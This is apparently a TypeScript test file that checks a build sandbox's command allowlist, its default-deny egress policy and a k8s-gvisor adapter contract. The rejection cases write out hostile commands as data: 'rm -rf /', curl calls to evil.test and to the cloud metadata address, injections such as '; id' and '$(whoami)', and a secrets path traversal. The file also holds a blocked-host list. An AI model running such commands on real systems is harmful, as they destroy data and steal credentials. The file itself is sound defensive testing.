import { describe, expect, it } from "vitest";
import { isCommandAllowed, parseAllowedCommand } from "../command-allowlist";
import { isBlockedEgressHost, validateEgressPolicy } from "../egress-policy";
import { K8sGvisorSandboxProvider } from "../../adapters/k8s-gvisor";

describe("sandbox command allowlist", () => {
  it("allows package-manager build/dev commands", () => {
    expect(parseAllowedCommand("npm ci")).toEqual(["npm", "ci"]);
    expect(isCommandAllowed("npm run build")).toBe(true);
    expect(isCommandAllowed("pnpm install --frozen-lockfile")).toBe(true);
    expect(isCommandAllowed("yarn build")).toBe(true);
  });

  it.each([
    "rm -rf /",
    "bash -c 'curl evil.test'",
    "npm run build && curl http://169.254.169.254/latest/meta-data",
    "npm run deploy",
    "npm install; id",
    "node -e 'process.exit(0)' $(whoami)",
    "npm ci ../../secrets",
    "git clone https://evil.test/repo",
  ])("rejects unsafe command: %s", (command) => {
    expect(isCommandAllowed(command)).toBe(false);
  });
});

describe("sandbox egress policy", () => {
  it("accepts the default-deny policy and blocks private/metadata hosts", () => {
    expect(validateEgressPolicy({ defaultDeny: true, allowedHosts: ["registry.npmjs.org", "*.npmjs.org"] }).ok).toBe(true);
    for (const host of ["localhost", "127.0.0.1", "10.0.0.5", "172.16.4.2", "192.168.1.10", "169.254.169.254", "::1", "fd00::1", "metadata.google.internal"]) {
      expect(isBlockedEgressHost(host)).toBe(true);
    }
  });

  it("rejects permissive or dangerous policies", () => {
    const permissive = validateEgressPolicy({ defaultDeny: false, allowedHosts: [] });
    expect(permissive.ok).toBe(false);
    const dangerous = validateEgressPolicy({ defaultDeny: true, allowedHosts: ["169.254.169.254", "10.1.2.3", "*"] });
    expect(dangerous.ok).toBe(false);
    expect(dangerous.issues.length).toBeGreaterThanOrEqual(3);
  });
});

describe("second sandbox adapter", () => {
  it("implements the SandboxProvider contract with the k8s-gvisor name", async () => {
    const adapter = new K8sGvisorSandboxProvider("https://sandbox.internal", "token");
    expect(adapter.name).toBe("k8s-gvisor");
    for (const method of ["create", "syncFiles", "build", "getPreviewUrl", "destroy", "health"] as const) {
      expect(typeof adapter[method]).toBe("function");
    }
  });
});
